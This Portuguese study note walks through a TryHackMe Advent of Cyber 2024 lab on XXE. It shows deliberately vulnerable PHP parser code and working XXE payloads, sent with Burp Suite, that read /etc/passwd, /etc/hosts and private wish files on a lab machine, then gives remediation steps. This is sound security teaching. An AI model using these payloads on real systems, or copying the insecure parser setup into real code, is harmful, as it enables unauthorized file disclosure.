---
tipo: curso
notion_id: 1c3b843c69aa817ba2dcc303abc29620
fonte_url: https://app.notion.com/p/1c3b843c69aa817ba2dcc303abc29620
titulo_original: '5'
caminho_original:
- GDS Defence
- Cursos
- Advent of Cyber 2024
- Desafios
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.941Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/pratica
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Advent of Cyber 2024/Desafios/5 1c3b843c69aa817ba2dcc303abc29620.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Advent of Cyber 2024
modulo: Aulas e materiais
---
# Advent of Cyber 2024 - 5

[[14 - Red Team e avaliação de segurança/Cursos/Advent of Cyber 2024/00 - Curso - Advent of Cyber 2024#Aulas e materiais|Advent of Cyber 2024]]

Nome: SOC-mas XX-what-ee?
Team: Red

# The Story

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730807266344.png)

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730283420107.png)

Os dias em Wareville passaram rapidamente, e os projetos da Software estavam quase concluídos, bem a tempo para o Natal. Uma noite, após encerrar o trabalho, Software estava passeando pela cidade quando encontrou um menino com uma expressão desanimada. Curioso, Software perguntou: "O que você gostaria de ganhar no Natal?" O menino respondeu com um suspiro: "Eu gostaria de um ursinho de pelúcia, mas sei que minha família não pode pagar por um."

Essa breve conversa despertou uma ideia na mente de Software — e se houvesse uma plataforma onde todos na cidade pudessem compartilhar seus desejos de Natal, e o gabinete do Prefeito pudesse ajudá-los a realizá-los? Animado com o potencial da ideia, Software a apresentou ao Prefeito Malware, que a abraçou imediatamente. O Prefeito incentivou a equipe a construir a plataforma para os habitantes de Wareville.

Com a dedicação e o esforço dos desenvolvedores, a plataforma logo ficou pronta e se tornou um sucesso instantâneo. Os moradores adoraram! No entanto, na pressa para cumprir o prazo de Natal, a equipe negligenciou algo crítico — testes completos de segurança. Até o Prefeito Malware contribuiu para desenvolver um recurso nas últimas horas. Agora, cabe a você garantir que o aplicativo esteja seguro e livre de vulnerabilidades. Você pode assegurar que a plataforma funcione com segurança para os moradores de Wareville?

---

# **Objetivos de Aprendizado**

- Compreender os conceitos básicos relacionados ao XML
    
    ![](https://tryhackme-images.s3.amazonaws.com/user-uploads/62a7685ca6e7ce005d3f3afe/room-content/62a7685ca6e7ce005d3f3afe-1730189972624.png)
    
- Explorar a vulnerabilidade **XML External Entity (XXE)** e seus componentes
- Aprender a explorar a vulnerabilidade
- Entender as medidas de remediação

---

# **Conceitos Importantes**

**Extensible Markup Language (XML)**

O XML é um método amplamente utilizado para transportar e armazenar dados em um formato estruturado que é facilmente compreensível por humanos e máquinas. Considere um cenário em que dois computadores precisam se comunicar e compartilhar dados. Ambos os dispositivos precisam concordar com um formato comum para trocar informações. Esse acordo (formato) é conhecido como **XML**. Você pode pensar no XML como um arquivo digital. Assim como um arquivo físico tem pastas com documentos rotulados, o XML usa **tags** para rotular e organizar informações. Essas tags funcionam como pastas que definem o tipo de dados armazenados. É assim que um XML se parece, um trecho simples de informações organizado de maneira estruturada:

```xml
<people>
   <name>Glitch</name>
   <address>Wareville</address>
   <email>glitch@wareville.com</email>
   <phone>111000</phone>
</people>
```

Neste caso, as tags `<people>`, `<name>`, `<address>`, etc., são como pastas em um arquivo físico, mas aqui elas armazenam dados sobre "Glitch". O conteúdo dentro das tags, como "Glitch", "Wareville" e "111000", representa os dados reais armazenados. A principal vantagem do XML é que ele é facilmente compartilhável e personalizável, permitindo a criação de suas próprias tags.

Neste caso, as tags **<people>**, **<name>**, **<address>**, etc., são como pastas em um arquivo físico, mas agora armazenam dados sobre Glitch. O conteúdo dentro das tags, como "**`Glitch`**," "**`Wareville`**," e "**`123-4567`**," representa os dados reais que estão sendo armazenados. Como mencionado antes, a principal vantagem do XML é que ele é facilmente compartilhável e personalizável, permitindo a criação de suas próprias tags.

---

### **Definição de Tipo de Documento (DTD)**

Agora que os dois computadores concordaram em compartilhar dados em um formato comum, o que dizer sobre a estrutura desse formato? É aqui que entra a DTD. Uma DTD é um conjunto de **regras** que define a estrutura de um documento XML. Assim como um esquema de banco de dados, ela funciona como um plano, informando quais elementos (tags) e atributos são permitidos no arquivo XML. Pense nela como uma diretriz que garante que o documento XML siga uma estrutura específica.

Por exemplo, se quisermos garantir que um documento XML sobre **`pessoas`** inclua sempre um **`nome`**, **`endereço`**, **`e-mail`**, e **`número de telefone`**, definiremos essas regras por meio de uma DTD, como mostrado abaixo:

```jsx
<!DOCTYPE people [
   <!ELEMENT people(name, address, email, phone)>
   <!ELEMENT name (#PCDATA)>
   <!ELEMENT address (#PCDATA)>
   <!ELEMENT email (#PCDATA)>
   <!ELEMENT phone (#PCDATA)>
]>
```

Neste exemplo, a DTD define os seguintes elementos:

- **`<!ELEMENT>`** especifica as tags permitidas, como **`name`**, **`address`**, **`email`**, e **`phone`**.
- **`#PCDATA`** significa "Character Data Parsed," ou seja, o conteúdo será texto simples.

Essa definição assegura que todos os documentos XML sigam essa estrutura predefinida, garantindo consistência e validade no compartilhamento de dados entre os sistemas.

### **Entidades**

Até agora, ambos os computadores concordaram sobre o formato, a estrutura dos dados e o tipo de dados que irão compartilhar. Entidades no **XML** são marcadores de posição que permitem a inserção de grandes blocos de dados ou a referência a arquivos internos ou externos. Elas ajudam a tornar o arquivo XML mais fácil de gerenciar, especialmente quando os mesmos dados são repetidos várias vezes. As entidades podem ser definidas internamente dentro do documento XML ou externamente, referenciando dados de uma fonte externa.

Por exemplo, uma entidade externa referencia dados de um arquivo ou recurso externo. No código a seguir, a entidade **`&ext;`** pode se referir a um arquivo externo localizado em "**`http://tryhackme.com/robots.txt`**", que seria carregado no XML, caso o sistema permita:

```jsx
<!DOCTYPE people [
   <!ENTITY ext SYSTEM "http://tryhackme.com/robots.txt">
]>
<people>
   <name>Glitch</name>
   <address>&ext;</address>
   <email>glitch@wareville.com</email>
   <phone>111000</phone>
</people>

```

Estamos discutindo especificamente entidades externas porque elas são uma das principais razões para a introdução da vulnerabilidade **XXE** caso não sejam gerenciadas adequadamente.

---

### **XML External Entity (XXE)**

Após entender o XML e como as entidades funcionam, podemos explorar a vulnerabilidade **XXE**. **XXE** é um ataque que explora **como os analisadores XML lidam com entidades externas**. Quando uma aplicação web processa um arquivo XML que contém uma entidade externa, o analisador tenta carregar ou executar qualquer recurso para o qual a entidade aponte. Se não houver a sanitização necessária, o atacante pode apontar a entidade para qualquer fonte ou código malicioso, causando comportamentos indesejados na aplicação.

Por exemplo, se um analisador XML vulnerável processar a seguinte definição de entidade externa:

```jsx
<!DOCTYPE people[
   <!ENTITY thmFile SYSTEM "file:///etc/passwd">
]>
<people>
   <name>Glitch</name>
   <address>&thmFile;</address>
   <email>glitch@wareville.com</email>
   <phone>111000</phone>
</people>

```

Aqui:

- A entidade **`&thmFile;`** refere-se ao arquivo sensível **`/etc/passwd`** no sistema.
- Quando o XML é processado, o analisador tenta carregar e exibir o conteúdo desse arquivo, expondo informações confidenciais ao atacante.

---

A vulnerabilidade **XXE** ocorre porque o analisador XML não foi configurado para bloquear o acesso a entidades externas ou validar adequadamente os dados recebidos. Isso permite que atacantes leiam arquivos confidenciais, enviem requisições para servidores internos ou externos e, em alguns casos, executem comandos arbitrários.

### **Conectando-se à Máquina**

Antes de prosseguir, revise as perguntas no cartão de conexão mostrado abaixo:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1731002645527.png)

1. Clique no botão verde **`Start Machine`** abaixo para iniciar a máquina virtual.
2. Enquanto a máquina virtual é iniciada, clique no botão **`Start AttackBox`** no topo da página e navegue pela aplicação **Wareville's WishVille** em **`http://MACHINE_IP`**.
3. Aguarde 1-2 minutos após a inicialização completa do sistema para permitir que os scripts automáticos sejam executados com sucesso.

---

### **Prática**

Agora que você entende os conceitos básicos relacionados ao **XML** e **XXE**, vamos analisar uma aplicação que permite aos usuários visualizar e adicionar produtos ao carrinho e realizar a atividade de checkout. Você pode acessar a aplicação Wareville hospedada em **`http://MACHINE_IP`**. Essa aplicação possibilita que os usuários façam seus pedidos de Natal.

---

### **Fluxo da Aplicação**

Como um testador de penetração, é importante analisar primeiro o fluxo da aplicação.

1. O usuário navegará pelos produtos e adicionará itens de interesse à lista de desejos em **`http://MACHINE_IP/product.php`**.
2. Clique no botão **`Add to Wishlist`** sob **`Wareville's Jolly Cap`**, conforme mostrado na imagem abaixo:

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730813202090.png)

### **Após adicionar produtos à lista de desejos**

1. **Acesse o carrinho:**
    
    Clique no botão **`Cart`** ou visite **`http://MACHINE_IP/cart.php`** para visualizar os produtos adicionados à lista de desejos.
    
2. **Proceda para o checkout:**
    
    Na página do carrinho, clique no botão **`Proceed to Checkout`** para continuar com a compra.
    

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730813300580.png)

1. **Complete o checkout:**Na página de checkout, insira qualquer nome e endereço de sua escolha, e clique em **`Complete Checkout`**. Você verá uma mensagem indicando que o desejo foi salvo, por exemplo:**"Wish successful. Your wish has been saved as Wish #21"**.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730813503366.png)

---

### **Explorando a página do desejo**

- A mensagem **Wish #21** indica os desejos feitos por um usuário no site.
- Ao clicar no link **Wish #21**, você será redirecionado para uma página proibida, pois os detalhes só estão acessíveis aos **administradores**.
- Vamos tentar contornar essa limitação e acessar os desejos de outras pessoas.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730813503096.png)

---

### **Interceptando a Requisição**

1. **Configuração do Burp Suite:**
    
    Para interceptar as requisições, configure o tráfego do navegador para ser roteado pelo Burp Suite.
    
2. **Iniciando o Burp Suite:**
    - No **AttackBox**, clique no ícone do **Burp Suite** para abri-lo.
    - Clique em **`Next`** na tela de introdução e depois em **`Start Burp`** para iniciar a ferramenta.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/62a7685ca6e7ce005d3f3afe/room-content/62a7685ca6e7ce005d3f3afe-1728456762740.png)

1. **Ative o proxy:**No Burp Suite, vá até a aba **`Settings`** no canto superior direito, habilite a opção **`Allow Burp's browser to run without a sandbox`** e feche a janela de configurações.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/62a7685ca6e7ce005d3f3afe/room-content/62a7685ca6e7ce005d3f3afe-1728459438650.png)

1. **Abra o navegador do Burp:**Vá até a aba **`Proxy -> Intercept`** e clique em **`Open browser`** para abrir o navegador configurado. Navegue até **`http://MACHINE_IP`**, e todas as requisições serão interceptadas e exibidas na aba **`Proxy -> HTTP history`**.

---

### **O que acontece no backend?**

1. **Requisição ao adicionar itens:**Quando você visita **`http://MACHINE_IP/product.php`** e clica em **`Add to Wishlist`**, uma chamada AJAX é feita para **`wishlist.php`**, enviando o seguinte XML como entrada:

```xml
<wishlist>
  <user_id>1</user_id>
  <item>
    <product_id>1</product_id>
  </item>
</wishlist>
```

- **`<product_id>`**: contém o ID do produto que foi adicionado (neste caso, **1**).
- Essa requisição será interceptada pelo Burp Suite para análise e modificação.

Seguindo esses passos, você poderá explorar a vulnerabilidade XXE e verificar como o sistema processa os dados enviados. 

`<wishlist>
  <user_id>1</user_id>
     <item>
       <product_id>1</product_id>
     </item>
</wishlist>`

### **Analisando o XML Original**

No XML original, a tag **`<product_id>`** contém o ID do produto, que neste caso é **1**. Esse XML é enviado como uma requisição **`POST`** para o endpoint **`wishlist.php`**, sendo processado pelo servidor.

### **Código PHP Vulnerável**

O código vulnerável do servidor é o seguinte:

```php
<?php
libxml_disable_entity_loader(false);
$wishlist = simplexml_load_string($xml_data, "SimpleXMLElement", LIBXML_NOENT);
echo "Item added to your wishlist successfully.";
?>
```

**Problema:**

A linha `libxml_disable_entity_loader(false)` permite ao analisador XML carregar entidades externas. A opção **`LIBXML_NOENT`** na função **`simplexml_load_string`** instrui o analisador a processar e resolver essas entidades externas, expondo o sistema a possíveis explorações.

---

### **Preparando o Payload Malicioso**

Podemos explorar a vulnerabilidade enviando um payload **XML** modificado que faz referência a uma entidade externa:

```xml
<!--?xml version="1.0" ?-->
<!DOCTYPE foo [<!ENTITY payload SYSTEM "/etc/hosts"> ]>
<wishlist>
  <user_id>1</user_id>
  <item>
    <product_id>&payload;</product_id>
  </item>
</wishlist>
```

**O que esse payload faz?**

1. A linha `<!ENTITY payload SYSTEM "/etc/hosts">` define uma entidade externa chamada **payload** que carrega o conteúdo do arquivo **`/etc/hosts`**.
2. Quando o XML é processado, o analisador substitui **`&payload;`** pelo conteúdo do arquivo especificado.
3. O servidor responde com o conteúdo do arquivo, expondo dados confidenciais.

---

### **Exploração com Burp Suite**

1. **Capturando a Requisição Original:**
    - Intercepte a requisição **`POST`** enviada para **`wishlist.php`** na aba **`Proxy`** do Burp Suite.
    - Clique com o botão direito na requisição capturada e selecione **`Send to Repeater`**.
2. **Modificando a Requisição no Repeater:**
    - Vá até a aba **`Repeater`** e localize a requisição enviada.
    - Substitua o XML original pelo payload malicioso:
        
        ```xml
        xml
        Copy code
        <!--?xml version="1.0" ?-->
        <!DOCTYPE foo [<!ENTITY payload SYSTEM "/etc/hosts"> ]>
        <wishlist>
          <user_id>1</user_id>
          <item>
            <product_id>&payload;</product_id>
          </item>
        </wishlist>
        
        ```
        
    - Clique em **`Send`** para enviar a requisição.
3. **Observando a Resposta:**
    - O servidor processará o payload e retornará o conteúdo do arquivo **`/etc/hosts`**, comprovando a vulnerabilidade **XXE**.

---

### **Impacto da Exploração**

A exploração desta vulnerabilidade permite:

1. **Exposição de arquivos confidenciais:** Qualquer arquivo no sistema acessível pelo servidor pode ser lido.
2. **Acesso a dados sensíveis:** O atacante pode obter informações críticas, como credenciais ou configurações do servidor.
3. **Uso mal-intencionado do servidor:** O servidor pode ser usado para fazer requisições indesejadas a outros sistemas.

---

### **Próximos Passos**

- Continue explorando enviando diferentes arquivos no payload para descobrir mais informações sensíveis.
- Tente acessar os desejos salvos mencionados anteriormente (como **Wish #21**) para validar o impacto total da vulnerabilidade.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730283613622.png)

### **Hora de Agir**

Agora que identificamos uma vulnerabilidade na aplicação, é hora de explorá-la! A McSkidy Software nos encarregou de encontrar falhas no sistema, e já descobrimos uma no endpoint **`wishlist.php`**. No entanto, nosso trabalho não termina aqui — vamos levar isso adiante para avaliar o impacto potencial dessa vulnerabilidade na aplicação.

---

### **Explorando Páginas Restritas**

Anteriormente, encontramos uma página acessível apenas por administradores, o que parece ser um alvo interessante. A ideia é utilizar a vulnerabilidade descoberta para acessar informações sensíveis, como os desejos colocados pelos moradores da cidade.

**Objetivo:**

Usar a vulnerabilidade para ler o conteúdo das páginas de desejos, mostrando toda a extensão dessa falha e ajudando McSkidy a proteger a plataforma.

---

### **Caminho Absoluto do Arquivo**

A página que só é acessível por administradores está localizada em **`/wishes/wish_1.txt`**. Para acessar esse arquivo, precisamos adivinhar o caminho absoluto. Geralmente, aplicações web estão hospedadas no diretório padrão do servidor, **`/var/www/html`**.

Com base nisso, vamos construir um novo payload para explorar essa vulnerabilidade e acessar o conteúdo dos arquivos de desejos.

`<!--?xml version="1.0" ?-->
<!DOCTYPE foo [<!ENTITY payload SYSTEM "/var/www/html/wishes/wish_1.txt"> ]>
<wishlist>
	<user_id>1</user_id>
	<item>
	       <product_id>&payload;</product_id>
	</item>
</wishlist>`

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730814018118.png)

Surpreendentemente, tivemos sorte de nossa suposição estar correta. O próximo passo é verificar se podemos visualizar mais desejos usando nossa descoberta. Para isso, vamos tentar substituir **`wish_1.txt`** por **`wish_2.txt`**.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1730814073518.png)

Como resultado, conseguimos visualizar o próximo desejo. Você pode notar que simplesmente incrementamos o número em **1**. Dado isso, você pode continuar verificando outros desejos e visualizar todos os desejos armazenados na aplicação.

Após iterar pelos desejos, demonstramos o impacto potencial da vulnerabilidade: qualquer pessoa que explorar essa falha pode ler os desejos enviados pelos moradores de Wareville.

---

## Conclusão

Foi confirmado que a aplicação estava vulnerável, mas os desenvolvedores não foram culpados, pois queriam apenas proporcionar algo especial para os moradores antes do Natal. No entanto, ficou evidente que ignorar os testes de segurança levou a uma aplicação que não gerencia adequadamente as requisições recebidas.

Assim que a vulnerabilidade foi descoberta, McSkidy coordenou rapidamente com os desenvolvedores para implementar as correções necessárias. A abordagem proativa abaixo ajudou a mitigar os riscos associados aos ataques **XXE**:

- **Desativar o Carregamento de Entidades Externas:**
    
    A correção principal é desativar o carregamento de entidades externas no analisador XML. Em PHP, por exemplo, você pode evitar **XXE** configurando:
    
    ```php
    libxml_disable_entity_loader(true);
    ```
    
    antes de processar o **XML**.
    
- **Validar e Sanitizar a Entrada do Usuário:**
    
    Sempre valide e sanitize as entradas **XML** recebidas dos usuários. Isso garante que apenas dados esperados sejam processados, reduzindo o risco de incluir conteúdo malicioso na requisição. Por exemplo, remova palavras-chave suspeitas como **`/etc/host`** e **`/etc/passwd`** das requisições.
    

---

## Descoberta Adicional

Após descobrir a vulnerabilidade, McSkidy imediatamente lembrou que existia um arquivo **CHANGELOG** na aplicação web, armazenado no seguinte endpoint:

[http://MACHINE_IP/CHANGELOG](http://machine_ip/CHANGELOG).

Ao verificar, foi possível ver que alguém inseriu o código vulnerável na aplicação após a equipe de Software ter concluído o projeto.

![](https://tryhackme-images.s3.amazonaws.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5dbea226085ab6182a2ee0f7-1729260978473.png)

---

Com essa descoberta, McSkidy ainda não conseguiu confirmar se o Prefeito intencionalmente tornou a aplicação vulnerável. No entanto, o Prefeito já havia levantado suspeitas, e McSkidy começou a formular teorias sobre o possível envolvimento dele.

## Responda às perguntas abaixo:

Qual é a flag descoberta após navegar pelos desejos?

Qual é a flag vista na possível prova de sabotagem?

### **Passo 1: Exploração Inicial com XXE**

1. **Identifique o endpoint vulnerável:**
    - O endpoint mencionado é `wishlist.php`, acessado através de uma requisição POST.
    - Intercepte a requisição no Burp Suite.
2. **Teste a vulnerabilidade XXE:**
    - Envie a carga XML maliciosa para o endpoint. Por exemplo:
        
        ```xml
        <!--?xml version="1.0"?-->
        <!DOCTYPE foo [<!ENTITY payload SYSTEM "/etc/hosts"> ]>
        <wishlist>
          <user_id>1</user_id>
          <item>
            <product_id>&payload;</product_id>
          </item>
        </wishlist>
        ```
        
    - Substitua `/etc/hosts` pelo caminho de um arquivo sensível conhecido para confirmar que a vulnerabilidade existe.

---

### **Passo 2: Acesse os Desejos**

1. **Determine o caminho absoluto dos arquivos de desejo:**
    - No texto, é sugerido que o diretório é `/var/www/html/wishes/`.
    - Teste o seguinte payload:
        
        ```xml
        <!--?xml version="1.0"?-->
        <!DOCTYPE foo [<!ENTITY payload SYSTEM "/var/www/html/wishes/wish_1.txt"> ]>
        <wishlist>
          <user_id>1</user_id>
          <item>
            <product_id>&payload;</product_id>
          </item>
        </wishlist>
        ```
        
    - Substitua `wish_1.txt` por `wish_2.txt`, incrementando até encontrar o arquivo contendo a flag.
2. **Recupere o conteúdo do arquivo:**
    - Verifique cada resposta para localizar a flag no formato `**{*******************}`.

---

### **Passo 3: Verifique a Sabotagem**

1. **Explore o arquivo CHANGELOG:**
    - Use um payload para acessar o arquivo `CHANGELOG` no diretório do sistema:
        
        ```xml
        <!--?xml version="1.0"?-->
        <!DOCTYPE foo [<!ENTITY payload SYSTEM "/var/www/html/CHANGELOG"> ]>
        <wishlist>
          <user_id>1</user_id>
          <item>
            <product_id>&payload;</product_id>
          </item>
        </wishlist>
        ```
        
    - Analise o conteúdo para identificar a flag associada ao possível ato de sabotagem.

---

### **Respostas Esperadas**

1. **Flag dos Desejos:**
    
    O texto dentro de um dos arquivos `wish_X.txt` no formato 
    
    `***{*******************}`.
    
2. **Flag do CHANGELOG:**
    
    Texto no arquivo CHANGELOG no formato 
    
    `***{***********************}`.
